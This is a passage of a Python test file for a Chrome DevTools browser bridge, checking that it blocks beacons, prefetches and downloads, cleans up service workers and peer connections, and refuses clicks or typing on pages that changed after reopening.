    chrome.after = {
        "Page.getFrameTree": [_document("N4")],
        "Page.stopLoading": [{"method": "Network.loadingFailed", "params": {"requestId": "N4"}}],
    }
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert "Target.closeTarget" not in chrome.methods()
    assert (home.path / hostchrome.TAB_FILE).exists()
    # a step the browser refuses: closed
    chrome.after = {}
    chrome.errors = {"Page.stopLoading": {"code": -32000, "message": "no"}}
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert len(_sent(chrome, "Target.closeTarget")) == 1
    assert not (home.path / hostchrome.TAB_FILE).exists()


def _request(request: str, kind: str = "Fetch", *, network: Any = None) -> Json:
    """A request of the tab other than a document, paused at its request."""
    params: Json = {
        "requestId": request,
        "networkId": request if network is None else network,
        "request": {"url": "https://example.com/data"},
        "resourceType": kind,
    }
    return {"method": "Fetch.requestPaused", "params": params}


def _reported(request: str, kind: str = "Fetch") -> Json:
    """`Network` reports the type of a request (before or after the browser pauses it)."""
    return {"method": "Network.requestWillBeSent", "params": {"requestId": request, "type": kind}}


def test_a_request_paused_before_its_type_is_reported_waits_for_the_report(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """#1743 (run 50445767379, job 155652594913): under load Chromium paused a `<link rel=prefetch>` as `Fetch` before
    `Network` reported it as `Other`; the bridge took it for a `fetch`, let it through and it reached this computer. A
    request paused as `fetch` or `XMLHttpRequest` before its report now waits for it, set aside: reported as `Other`
    it is failed, reported as `Fetch` it goes on and is waited for at the end; never reported within `REPORT_SECONDS`
    it is failed (fail closed). A response, and a request without a network ID (which no report can name), do not
    wait."""
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.calls.clear()
    chrome.after = {
        "Page.getFrameTree": [
            _request("V1"),  # the prefetch: paused first, reported after
            _reported("V1", "Other"),
            _request("V2", "XHR"),  # a `fetch`, paused first as well
            _reported("V2"),
            _request("V6", "XHR"),  # paused as `XMLHttpRequest`, reported as what it is: a prefetch
            _reported("V6", "Other"),
            _request("V3", network=7),
        ],
        "Page.stopLoading": [{"method": "Network.loadingFinished", "params": {"requestId": "V2"}}],
    }
    operate(home, user_home, "host.browser.snapshot", {})
    blocked = [{"requestId": name, "errorReason": "BlockedByClient"} for name in ("V1", "V6")]
    assert _sent(chrome, "Fetch.failRequest") == blocked
    assert _sent(chrome, "Fetch.continueRequest") == [{"requestId": "V2"}, {"requestId": "V3"}]
    assert "Target.closeTarget" not in chrome.methods()
    # one reported as `Fetch` after its pause is waited for at the end: neither answered nor ended, the tab is closed
    chrome.after = {"Page.getFrameTree": [_request("V7"), _reported("V7")]}
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert _sent(chrome, "Fetch.continueRequest") == [{"requestId": "V7"}]
    assert _sent(chrome, "Target.closeTarget") == [{"targetId": "T1"}]
    operate(home, user_home, "host.browser.snapshot", {})  # a new tab
    # never reported: failed once `REPORT_SECONDS` passed, before the end of the operation begins (`_settle`, whose
    # first step closes the page's peer connections and would fail every request set aside as well)
    monkeypatch.setattr(hostchrome, "REPORT_SECONDS", -1.0)
    chrome.after = {"Page.getFrameTree": [_request("V4"), _answered("V5", 200, [])]}
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert _sent(chrome, "Fetch.failRequest") == [{"requestId": "V4", "errorReason": "BlockedByClient"}]
    assert _sent(chrome, "Fetch.continueRequest") == [{"requestId": "V5"}]  # a response goes on as it is
    steps = [(call["method"], call["params"]) for call in chrome.calls]
    failed = steps.index(("Fetch.failRequest", {"requestId": "V4", "errorReason": "BlockedByClient"}))
    assert failed < steps.index(("Runtime.evaluate", {"expression": hostchrome.CLOSE_PEERS_JS}))


def test_requests_kept_alive_beyond_the_page_are_refused_and_every_request_let_through_is_waited_for(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 2 of #1044 at aab3c99, defect 1: a beacon, a hyperlink's `ping`, a policy's report, a prefetch and a
    request of the type `Other` (by the paused type, or by the type `Network` reported first) are failed at their
    request; every other request the bridge let through is waited for at the end of the operation until it is answered
    or ends - one that does not within `END_SECONDS` closes the tab; one of a frame that is gone is no longer reported
    and not waited for; a request after the end is failed."""
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.calls.clear()
    chrome.after = {
        "Page.getFrameTree": [
            _request("P1", "Ping"),
            _request("P2", "CSPViolationReport"),
            _request("P3", "Prefetch"),
            _request("P4", "Other"),
            # a prefetch: reported as `Other` before the browser pauses it as `Fetch`
            {"method": "Network.requestWillBeSent", "params": {"requestId": "P5", "type": "Other"}},
            _request("P5"),
            _reported("Q0"),
            _request("Q0"),
            _reported("Q1"),
            _request("Q1"),
        ],
        "Page.stopLoading": [
            # answered (its final response: no redirect can follow; a body the page never reads ends neither way)
            {"method": "Network.responseReceived", "params": {"requestId": "Q0", "response": {}}},
            {"method": "Network.loadingFinished", "params": {"requestId": "Q1"}},
            _request("Q2"),
        ],
    }
    operate(home, user_home, "host.browser.snapshot", {})
    blocked = [{"requestId": name, "errorReason": "BlockedByClient"} for name in ("P1", "P2", "P3", "P4", "P5", "Q2")]
    assert _sent(chrome, "Fetch.failRequest") == blocked
    assert _sent(chrome, "Fetch.continueRequest") == [{"requestId": "Q0"}, {"requestId": "Q1"}]
    assert "Target.closeTarget" not in chrome.methods()
    # one that neither answers nor ends: the tab is closed; one without a network ID is not waited for
    chrome.after = {"Page.getFrameTree": [_reported("Q3"), _request("Q3"), _request("Q4", network=7)]}
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert _sent(chrome, "Target.closeTarget") == [{"targetId": "T1"}]
    chrome.after = {"Page.getFrameTree": [_request("Q5", network=7)]}
    operate(home, user_home, "host.browser.snapshot", {})  # a new tab
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert "Target.closeTarget" not in chrome.methods()
    # one of a frame whose session ended is waited for all the same (Review 2 of #1044 at a349734, defect 2): the tab is
    # closed, its address kept; an `XMLHttpRequest` and a subresource end with their document and are not waited for
    chrome.history = {"currentIndex": 0, "entries": [{"url": "https://example.com/x"}]}
    chrome.after = {
        "Page.getFrameTree": [
            _reported("Q6"),
            {**_request("Q6"), "sessionId": "W-F"},
            {"method": "Network.requestWillBeSent", "params": {"requestId": "Q7", "type": "XHR"}},
            _request("Q7", "XHR"),
            _request("Q8", "Image"),
        ],
        "Page.stopLoading": [{"method": "Target.detachedFromTarget", "params": {"sessionId": "W-F"}}],
    }
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert _sent(chrome, "Target.closeTarget") == [{"targetId": "T2"}]
    assert {str(home.path): "https://example.com/x"} == hostchrome.KEPT
    reported = {"method": "Network.requestWillBeSent", "params": {"requestId": "Q7", "type": "XHR"}}
    chrome.after = {"Page.getFrameTree": [reported, _request("Q7", "XHR"), _request("Q8", "Image")]}
    operate(home, user_home, "host.browser.snapshot", {})  # a new tab, the address opened again
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert "Target.closeTarget" not in chrome.methods()


def _answered(request: str, code: int, headers: list[Json], *, kind: str = "Fetch") -> Json:
    """A subresource of the tab paused at its response."""
    params = {
        "requestId": request,
        "networkId": request,
        "request": {"url": "https://example.com/data"},
        "resourceType": kind,
        "responseStatusCode": code,
        "responseHeaders": headers,
    }
    return {"method": "Fetch.requestPaused", "params": params}


def test_a_subresource_goes_on_without_the_endpoints_of_the_browsers_reports(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 2 of #1044 at a349734, defect 6: every response of the tab is paused; a subresource's goes on as it is,
    without `NEL`, `Report-To` and `Reporting-Endpoints` (the browser would send its reports later, apart from the tab);
    a redirect goes on and is paused again at its next request."""
    plain = {"name": "Content-Type", "value": "text/plain"}
    reporting = [{"name": "NEL", "value": "{}"}, {"name": "Report-To", "value": "{}"}, plain]
    chrome.network = [_answered("S1", 302, []), _answered("S2", 200, reporting), _answered("S3", 200, [plain])]
    assert operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})["ok"] is True
    assert {"requestId": "S1"} in _sent(chrome, "Fetch.continueRequest")
    assert {"requestId": "S3"} in _sent(chrome, "Fetch.continueRequest")
    answered = {"requestId": "S2", "responseCode": 200, "responseHeaders": [plain]}
    assert _sent(chrome, "Fetch.continueResponse") == [answered]
    enabled = [call for call in chrome.calls if call["method"] == "Fetch.enable"]
    assert [(call["params"], call.get("sessionId")) for call in enabled] == [
        ({"patterns": hostchrome.PATTERNS}, "S-T1"),
        ({"patterns": hostchrome.BROWSER_PATTERNS}, None),
    ]


def test_a_frame_that_ran_before_the_checks_and_a_window_the_tab_opened_get_every_request_failed(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 2 of #1044 at a349734, defects 1 and 2: a frame the browser attached without waiting for the bridge (a
    sandboxed `srcdoc` frame) and a window the tab opened ran without `REFUSE_JS`: every request of them - seen through
    the browser's own session - is failed; the window gets `REFUSE_JS` and is closed. A request the browser's session
    paused for a frame that is not the tab's - the owner's - goes on untouched."""

    def browser_paused(request: str, frame: str, network: str = "") -> Json:
        params: Json = {"requestId": request, "frameId": frame, "networkId": network or request}
        params.update(request={"url": "https://example.com/x"}, resourceType="Image")
        return {"method": "Fetch.requestPaused", "params": params, "sessionId": None}

    tab_paused = {**_request("N1", "Image"), "sessionId": "S-T1"}
    tab_paused["params"]["frameId"] = "T1"
    chrome.after = {
        "Page.navigate": [
            {**_attached("iframe", "SB", "about:srcdoc", False), "sessionId": "S-T1"},
            _page_attached("W1", "T1", True),
            browser_paused("B1", "SB"),
            browser_paused("B2", "W1"),
            browser_paused("B3", "OWNER"),
            tab_paused,
            browser_paused("B4", "T1", "N1"),  # paused by the tab's own session first: judged as the tab's
            browser_paused("B5", "T1"),  # paused by the browser's session only: its frame's checks do not stand
        ]
    }
    assert operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})["ok"] is True
    failed = _sent(chrome, "Fetch.failRequest")
    for request in ("B1", "B2", "B5"):
        assert {"requestId": request, "errorReason": "BlockedByClient"} in failed
    assert {"requestId": "B3"} in _sent(chrome, "Fetch.continueRequest")
    assert {"requestId": "B4"} in _sent(chrome, "Fetch.continueRequest")
    evaluated = [call for call in chrome.calls if call.get("sessionId") == "B-W1"]
    assert [call["method"] for call in evaluated] == ["Runtime.evaluate"]
    assert evaluated[0]["params"] == {"expression": hostchrome.REFUSE_JS}
    assert {"targetId": "W1"} in _sent(chrome, "Target.closeTarget")


def test_only_the_tabs_own_page_events_end_a_navigate(chrome: FakeChrome) -> None:
    """Review 2 of #1044 at aab3c99, defect 4: the load of a frame in a process of its own (its own protocol session)
    or an event of the browser's own session is no load of the tab."""
    browser = hostchrome.Browser(chrome.url, time.monotonic() + 5)
    try:
        browser.own = "S"
        browser.event({"method": hostchrome.LOADED, "params": {}, "sessionId": "W-frame"})
        browser.event({"method": hostchrome.LOADED, "params": {}})
        assert browser.events == []
        browser.event({"method": hostchrome.LOADED, "params": {}, "sessionId": "S"})
        assert browser.events == [hostchrome.LOADED]
    finally:
        browser.close()


def _navigated(chrome: FakeChrome) -> list[str]:
    return [str(call["params"]["url"]) for call in chrome.calls if call["method"] == "Page.navigate"]


def test_the_tab_shows_blank_between_operations_and_the_next_operation_opens_its_address_again(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 9 of #1044 at 866ff36, defect I: at the end of every operation the address of the tab's main frame
    (its navigation history) is kept in memory and the tab is sent to `BLANK` before it is frozen; the next operation
    that is no `navigate` opens the kept address again first; a `BLANK` that does not open closes the tab."""
    chrome.history = {"currentIndex": 1, "entries": [{"url": "https://a.example/"}, {"url": "https://example.com/x"}]}
    operate(home, user_home, "host.browser.snapshot", {})
    assert _navigated(chrome) == [hostchrome.BLANK]
    blanked = chrome.calls.index(next(call for call in chrome.calls if call["method"] == "Page.navigate"))
    freezing = [index for index, call in enumerate(chrome.calls) if call["params"].get("state") == "frozen"]
    assert blanked < freezing[0]
    assert {str(home.path): "https://example.com/x"} == hostchrome.KEPT
    # the next snapshot opens it again before it reads the page; a page without a web address is not kept
    chrome.calls.clear()
    chrome.history = {"currentIndex": 0, "entries": [{"url": hostchrome.BLANK}]}
    operate(home, user_home, "host.browser.snapshot", {})
    assert _navigated(chrome) == ["https://example.com/x", hostchrome.BLANK]
    reopened = chrome.methods().index("Page.navigate")
    assert reopened < next(
        i for i, call in enumerate(chrome.calls) if call["params"].get("expression") == hostchrome.PAGE_JS
    )
    assert hostchrome.KEPT == {}
    # a navigate opens its own address, not the kept one
    chrome.history = {"currentIndex": 0, "entries": [{"url": "https://example.com/y"}]}
    operate(home, user_home, "host.browser.snapshot", {})
    chrome.calls.clear()
    operate(home, user_home, "host.browser.navigate", {"url": "https://other.example/"})
    assert _navigated(chrome) == ["https://other.example/", hostchrome.BLANK]
    # odd histories keep nothing
    for odd in ({"currentIndex": 3, "entries": []}, {"currentIndex": 0, "entries": ["odd"]}, {"entries": "odd"}):
        chrome.history = odd
        operate(home, user_home, "host.browser.snapshot", {})
        assert hostchrome.KEPT == {}
    # a `BLANK` that does not open: the tab is closed; its address stays, and the next operation opens it again in a
    # new tab (Review 2 of #1044 at a349734, defect 3)
    chrome.history = {"currentIndex": 0, "entries": [{"url": "https://example.com/z"}]}
    chrome.blanked = {"frameId": "F", "errorText": "net::ERR_ABORTED"}
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert _sent(chrome, "Target.closeTarget") == [{"targetId": "T1"}]
    assert {str(home.path): "https://example.com/z"} == hostchrome.KEPT
    assert not (home.path / hostchrome.TAB_FILE).exists()
    assert hostchrome.reopening(home, "host.browser.snapshot") == "https://example.com/z"
    # one that does not load within `END_SECONDS`: closed as well
    chrome.blanked, chrome.blank_loads = {"frameId": "F"}, False
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert _navigated(chrome)[0] == "https://example.com/z"  # in the new tab
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert len(_sent(chrome, "Target.closeTarget")) == 1
    assert not (home.path / hostchrome.TAB_FILE).exists()
    # off or the operation's time forgets it
    assert refused(home, user_home, "host.browser.snapshot", {}, watch=Watch(after=1)) == "off"
    assert hostchrome.KEPT == {}


def test_after_a_reopen_click_and_type_go_on_only_on_the_page_the_session_saw(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 10 of #1044 at 1c9bab3, defect J: after the kept address is opened again, a `click` or `type` goes
    on only when the reopened page's snapshot is the one the session last saw; else it is refused (`REOPENED`) with
    the reopened page's snapshot, which the session has then seen; one without a snapshot seen is refused as well;
    `snapshot`, `screenshot`, `evaluate` and `navigate` go on; the owner's question names the address requested
    again."""
    chrome.history = {"currentIndex": 0, "entries": [{"url": "https://example.com/x"}]}
    request = fresh(type="host.browser.click")
    assert "requests again" not in hostbridge.describe(request, {"target": "e1"}, home)  # no tab yet
    assert operate(home, user_home, "host.browser.snapshot", {})["snapshot"] == chrome.snapshot["text"]
    seen = hostchrome.Read(chrome.snapshot["text"], {"e1": "P1"}, True, "PAGE1")
    assert {str(home.path): seen} == hostchrome.SEEN
    shown = hostbridge.describe(request, {"target": "e1"}, home)
    assert "First it requests again the page the last operation showed: https://example.com/x" in shown
    navigate = fresh(type="host.browser.navigate")
    assert "requests again" not in hostbridge.describe(navigate, {"url": "https://example.com/"}, home)
    # the same page: the click goes on
    chrome.calls.clear()
    assert operate(home, user_home, "host.browser.click", {"target": "e1"})["ok"] is True
    assert "Input.dispatchMouseEvent" in chrome.methods()
    # a page that reads otherwise: refused, with its snapshot - and that one is what the session saw
    chrome.snapshot = {"text": '- button "Delete" [ref=e1]', "prints": {"e1": "P1"}, "page": "PAGE1"}
    chrome.calls.clear()
    acting: list[tuple[str, Json]] = [
        ("host.browser.click", {"target": "e1"}),
        ("host.browser.type", {"target": "e1", "text": "x"}),
    ]
    for op_type, params in acting:
        found = operate(home, user_home, op_type, params)
        shown_now = chrome.snapshot["text"]
        assert (found["ok"], found["error"], found["snapshot"]) == (False, hostchrome.REOPENED, shown_now)
        chrome.snapshot = {"text": '- button "Keep" [ref=e1]', "prints": {"e1": "P1"}, "page": "PAGE1"}
    assert "Input.dispatchMouseEvent" not in chrome.methods()
    assert "Input.insertText" not in chrome.methods()
    assert operate(home, user_home, "host.browser.type", {"target": "e1", "text": "x", "snapshot": False})["ok"]
    # nothing seen (the last answer had no snapshot): refused; the reading operations go on
    assert operate(home, user_home, "host.browser.click", {"target": "e1"})["error"] == hostchrome.REOPENED
    chrome.images = ["iVBORw0KGgo="]
    reading: list[tuple[str, Json]] = [
        ("host.browser.evaluate", {"expression": "1", "snapshot": False}),
        ("host.browser.screenshot", {}),
        ("host.browser.snapshot", {}),
        ("host.browser.navigate", {"url": "https://example.com/"}),
    ]
    for op_type, params in reading:
        assert operate(home, user_home, op_type, params)["ok"] is True
    # a tab closed at the end of an operation keeps what was seen; off forgets it
    chrome.blanked = {"frameId": "F", "errorText": "net::ERR_ABORTED"}
    operate(home, user_home, "host.browser.snapshot", {})
    assert str(home.path) in hostchrome.SEEN
    assert refused(home, user_home, "host.browser.snapshot", {}, watch=Watch(after=1)) == "off"
    assert hostchrome.SEEN == {}


def test_after_a_reopen_only_an_element_the_session_saw_is_acted_on(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 11 of #1044 at 9017e52, defect K: after a reopen a ref acts only on the element with the
    fingerprint the session saw behind it, a selector only on one of the seen fingerprints, and nothing on a snapshot
    that was cut (`MAX_SNAPSHOT` or a value); the bridge's reads run in its own world, made again when the browser
    forgot it."""
    chrome.history = {"currentIndex": 0, "entries": [{"url": "https://example.com/x"}]}

    def acted(target: str, located: str | None) -> bool:
        chrome.located = {"x": 1, "y": 1, "print": located, "covered": False}
        chrome.calls.clear()
        operate(home, user_home, "host.browser.click", {"target": target})
        return "Input.dispatchMouseEvent" in chrome.methods()

    operate(home, user_home, "host.browser.snapshot", {})
    assert [acted("e1", "OTHER"), acted("e1", "P1")] == [False, True]  # another element behind the same ref
    assert [acted("#a", "OTHER"), acted("#a", "P1"), acted("#a", None)] == [False, True, False]
    worlds = [call for call in chrome.calls if call["method"] == "Page.createIsolatedWorld"]
    assert [call["params"] for call in worlds] == [{"frameId": "T1", "worldName": hostchrome.WORLD}]  # once per page
    evaluated = [call["params"] for call in chrome.calls if call["method"] == "Runtime.evaluate"]
    assert {found.get("contextId") for found in evaluated} - {None} == {7}
    assert {found["expression"] for found in evaluated if "contextId" not in found} == {hostchrome.CLOSE_PEERS_JS}
    # Review 1 pass 12, defect L: the whole page must be the one seen (its markup and form state), its fingerprint known
    for page in ("PAGE2", None):
        chrome.snapshot = {"text": '- link "More" [ref=e1]', "prints": {"e1": "P1"}, "page": "PAGE1"}
        operate(home, user_home, "host.browser.snapshot", {})
        chrome.snapshot = {"text": '- link "More" [ref=e1]', "prints": {"e1": "P1"}, "page": page}
        assert acted("e1", "P1") is False
    # a snapshot cut at its bound, or with a value cut: not comparable after a reopen
    for cut in ({"truncated": True}, {"partial": True}):
        chrome.snapshot = {"text": '- link "More" [ref=e1]', "prints": {"e1": "P1"}, "page": "PAGE1", **cut}
        operate(home, user_home, "host.browser.snapshot", {})
        assert acted("e1", "P1") is False
    chrome.snapshot = {"text": '- link "More" [ref=e1]', "truncated": False, "prints": "odd", "page": "PAGE1"}
    operate(home, user_home, "host.browser.snapshot", {})
    assert acted("e1", "P1") is False  # no fingerprint seen behind e1
    # a world the browser no longer knows is made again; one it does not make fails the operation
    chrome.snapshot = {"text": '- link "More" [ref=e1]', "truncated": False, "prints": {"e1": "P1"}, "page": "PAGE1"}
    chrome.history = {}
    operate(home, user_home, "host.browser.snapshot", {})  # nothing kept: no reopen below
    chrome.once = {"Runtime.evaluate": {"code": -32000, "message": "Cannot find context with specified id"}}
    chrome.calls.clear()
    assert operate(home, user_home, "host.browser.snapshot", {})["ok"] is True
    assert chrome.methods().count("Page.createIsolatedWorld") == 2
    chrome.world = {"executionContextId": "odd"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"


def test_a_click_presses_only_a_target_that_held_still_and_is_free_at_the_press(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Review 1 pass 13 of #1044 at 251ca05, defect N: the target's position must hold still before the pointer moves
    (`MOVING` after `HOLD_SECONDS`); with the pointer on it the bridge reads again - another element at the point
    (`COVERED`), a point that moved (`MOVING`) or after a reopen a page other than the one seen (`REOPENED`) refuse
    the press; a press the guard stopped is `COVERED`; the guard is ended in every path."""

    def clicked(**changes: Any) -> Json:
        for name, value in changes.items():
            setattr(chrome, name, value)
        chrome.calls.clear()
        return operate(home, user_home, "host.browser.click", {"target": "e1"})

    def pressed() -> bool:
        kinds = [call["params"]["type"] for call in chrome.calls if call["method"] == "Input.dispatchMouseEvent"]
        return "mousePressed" in kinds

    def released() -> bool:  # the guard's end was asked for
        return any(
            hostchrome.GUARD in call["params"].get("expression", "")
            and "addEventListener" not in call["params"]["expression"]
            for call in chrome.calls
            if call["method"] == "Runtime.evaluate"
        )

    assert clicked()["ok"] is True
    assert (pressed(), released()) == (True, True)
    for guarded, error in (
        ("odd", hostchrome.COVERED),
        ({"x": 10, "y": 20.5, "covered": True, "page": "PAGE1"}, hostchrome.COVERED),
        ({"x": 10, "y": 60.5, "covered": False, "page": "PAGE1"}, hostchrome.MOVING),
    ):
        found = clicked(guarded=guarded)
        assert (found["ok"], found["error"], pressed(), released()) == (False, error, False, True)
    found = clicked(guarded=None, blocked={"blocked": True, "reached": True})
    assert (found["ok"], found["error"], pressed(), released()) == (False, hostchrome.COVERED, True, True)
    # a press that reached no element - the browser delivered nothing (Review 1 pass 17 at 8dea77d, defect P) - and a
    # guard's end that does not read: never `ok`
    for odd in ({"blocked": False, "reached": False}, "odd"):
        found = clicked(blocked=odd)
        assert (found["ok"], found["error"]) == (False, hostchrome.UNDELIVERED if odd != "odd" else hostchrome.COVERED)
    # a new document meanwhile (the click navigated): reached
    assert clicked(blocked=None)["ok"] is True
    # after a reopen: the page at the press must be the one seen
    chrome.blocked = {"blocked": False, "reached": True}
    chrome.history = {"currentIndex": 0, "entries": [{"url": "https://example.com/x"}]}
    operate(home, user_home, "host.browser.snapshot", {})
    assert clicked()["ok"] is True
    operate(home, user_home, "host.browser.snapshot", {})
    found = clicked(guarded={"x": 10, "y": 20.5, "covered": False, "page": "CHANGED"})
    assert (found["ok"], found["error"], pressed()) == (False, hostchrome.REOPENED, False)
    # a target that never holds still within `HOLD_SECONDS`
    monkeypatch.setattr(hostchrome, "HOLD_SECONDS", -1.0)
    found = clicked(guarded=None)
    assert (found["ok"], found["error"], pressed()) == (False, hostchrome.MOVING, False)
    # a guard whose end cannot be read counts as one that stopped the press
    operation = hostchrome.Operation(cast(Any, None), "S-T1", cast(Any, Watch()))

    def failing(expression: str) -> Any:
        raise hostchrome.ProtocolError("gone")

    monkeypatch.setattr(operation, "value", failing)
    assert operation.release() == (True, False)
    assert operation.unsent() == hostchrome.UNREACHED  # a watch of an Enter whose end cannot be read: not reached


def test_a_typed_enter_that_did_not_reach_the_page_or_send_its_form_is_never_answered_ok(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 17 of #1044 at 8dea77d, defect P: a `type` with `submit` watches its Enter in the bridge's own
    world (`KEYS_JS`); an Enter that did not reach the page is refused (`UNREACHED`), a form an undefended Enter in a
    text-like `<input>` should have sent and that was not sent as well, with its own text (`UNSUBMITTED`; pass 18 at
    07e8a55, defect Q); a form the page kept from being sent, a field whose Enter sends no form (a `<textarea>`), or
    a new document meanwhile are `ok`."""
    typing = {"target": "e1", "text": "x", "submit": True}
    base = {"down": True, "seen": True, "prevented": False, "submitted": False, "implicit": True}
    for keys, error in (
        (base, hostchrome.UNSUBMITTED),
        ({**base, "down": False}, hostchrome.UNREACHED),
        ("odd", hostchrome.UNREACHED),
        ({**base, "submitted": True}, None),
        ({**base, "prevented": True}, None),
        ({**base, "seen": False}, None),
        ({**base, "implicit": False}, None),
        (None, None),
    ):
        chrome.keys = keys
        found = operate(home, user_home, "host.browser.type", typing)
        assert (found["ok"], found.get("error")) == (error is None, error), keys
        assert any(hostchrome.KEYS in call["params"].get("expression", "") for call in chrome.calls)
    # without `submit` no Enter is pressed and nothing is watched
    chrome.calls.clear()
    assert operate(home, user_home, "host.browser.type", {"target": "e1", "text": "x"})["ok"] is True
    assert not any(hostchrome.KEYS in str(call["params"].get("expression", "")) for call in chrome.calls)


def test_the_bridge_opens_its_tab_as_a_window_of_its_own_in_the_background(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 1 pass 17 of #1044 at 8dea77d, defect P: the tab is a window of its own, never brought to the front."""
    operate(home, user_home, "host.browser.snapshot", {})
    made = [call["params"] for call in chrome.calls if call["method"] == "Target.createTarget"]
    assert made == [{"url": hostchrome.BLANK, "newWindow": True, "background": True}]
    assert "Target.activateTarget" not in chrome.methods()


def test_a_download_of_the_tab_is_failed_or_cancelled_and_the_owners_go_on(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 2 of #1044 at 2eb6f0d, defect 3: a document that is an attachment, of a type the browser does not show,
    or without a type and binary is failed at its response; a download a frame of the tab begins is cancelled, one of
    the owner's goes on."""
    attachment = [{"name": "Content-Disposition", "value": 'Attachment; filename="a"'}]
    chrome.network = [
        responded("A1", 200, attachment),
        responded("A2", 200, [{"name": "Content-Type", "value": "application/octet-stream"}]),
        responded("A3", 200, [{"name": "Content-Disposition", "value": "inline"}]),
        responded("A4", 200, [{"name": "Content-Type", "value": "image/svg+xml; charset=utf-8"}]),
        responded("A5", 200, [{"name": "Content-Type", "value": "application/atom+xml"}]),
        responded("A6", 200, [{"name": "Content-Type", "value": " ; x"}]),
    ]
    chrome.after = {
        "Page.navigate": [
            {"method": "Page.frameAttached", "params": {"frameId": "SUB"}},
            {"method": "Browser.downloadWillBegin", "params": {"frameId": "SUB", "guid": "G1"}, "sessionId": None},
            {"method": "Browser.downloadWillBegin", "params": {"frameId": "T1", "guid": "G2"}, "sessionId": None},
            {"method": "Browser.downloadWillBegin", "params": {"frameId": "OWNER", "guid": "G3"}, "sessionId": None},
        ]
    }
    operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert [found["requestId"] for found in _sent(chrome, "Fetch.failRequest")] == ["A1", "A2"]
    assert [found["requestId"] for found in _sent(chrome, "Fetch.fulfillRequest")] == ["A3", "A4", "A5", "A6"]
    assert _sent(chrome, "Browser.cancelDownload") == [{"guid": "G1"}, {"guid": "G2"}]
    # without a type: a binary body is failed, a text one shown
    chrome.calls.clear()
    chrome.after = {}
    for request, body in (("B1", b"PK\x03\x04zip"), ("B2", b"<p>text</p>")):
        chrome.network, chrome.body = [responded(request, 200)], body
        operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert [found["requestId"] for found in _sent(chrome, "Fetch.failRequest")] == ["B1"]
    assert [found["requestId"] for found in _sent(chrome, "Fetch.fulfillRequest")] == ["B2"]
    # the frames of a kept tab come from its frame tree
    chrome.frames["T1"] = {
        "frameTree": {
            "frame": {"id": "T1", "url": "https://example.com/"},
            "childFrames": [{"frame": {"id": "C1"}}, "odd"],
        }
    }
    chrome.after = {
        "Page.getFrameTree": [
            {"method": "Browser.downloadWillBegin", "params": {"frameId": "C1", "guid": "G4"}, "sessionId": None}
        ]
    }
    chrome.calls.clear()
    operate(home, user_home, "host.browser.snapshot", {})
    assert _sent(chrome, "Browser.cancelDownload") == [{"guid": "G4"}]
    assert hostchrome._frame_ids("odd") == set()


def test_the_peers_of_every_frame_are_closed_at_the_end_and_a_gone_frame_is_no_failure(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """Review 2 of #1044 at 2eb6f0d, defect 2: every document of the tab and its frames keeps its peer connections and
    media (`PEERS_JS`, before its own script); the end of the operation closes them in the tab and in each frame of
    its own process - a frame gone meanwhile does not keep the tab from settling."""
    chrome.network = [
        _attached("iframe", "F1", "https://ads.example/", True),
        # a frame's attach without a session of its own: nothing to close in it
        {"method": "Target.attachedToTarget", "params": {"targetInfo": {"type": "iframe", "targetId": "F2"}}},
    ]
    chrome.errors = {"Runtime.evaluate": {"code": -32000, "message": "gone"}}
    # the page's own read fails as well (`failed`); the end still settles and freezes the tab
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    added = [call for call in chrome.calls if call["method"] == "Page.addScriptToEvaluateOnNewDocument"]
    peers = [call for call in added if call["params"]["source"] == hostchrome.PEERS_JS]
    refusing = [call for call in added if call["params"]["source"] == hostchrome.REFUSE_JS]
    assert len(peers) + len(refusing) == len(added)
    assert [call.get("sessionId") for call in peers] == ["S-T1", "W-F1", None]
    assert [call.get("sessionId") for call in refusing] == ["S-T1", "W-F1", None]
    closing = [
        call.get("sessionId") for call in chrome.calls if call["params"].get("expression") == hostchrome.CLOSE_PEERS_JS
    ]
    assert closing == ["S-T1", "W-F1"]
    assert chrome.methods().count("Page.setWebLifecycleState") == 2  # woken, then frozen: settled
    assert "Target.closeTarget" not in chrome.methods()


def test_service_worker_registrations_that_appear_during_an_operation_are_unregistered(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    """The backstop of Review 1 pass 4 at ee5bd9b, defect C: after the tab is frozen, every registration that appeared
    while the operation ran is unregistered whatever its state - only those, and only for an origin the tab loaded;
    the registrations there were before (the owner's) stay."""
    before = [
        {"registrationId": "1", "scopeURL": "https://example.com/owner/", "isDeleted": False},
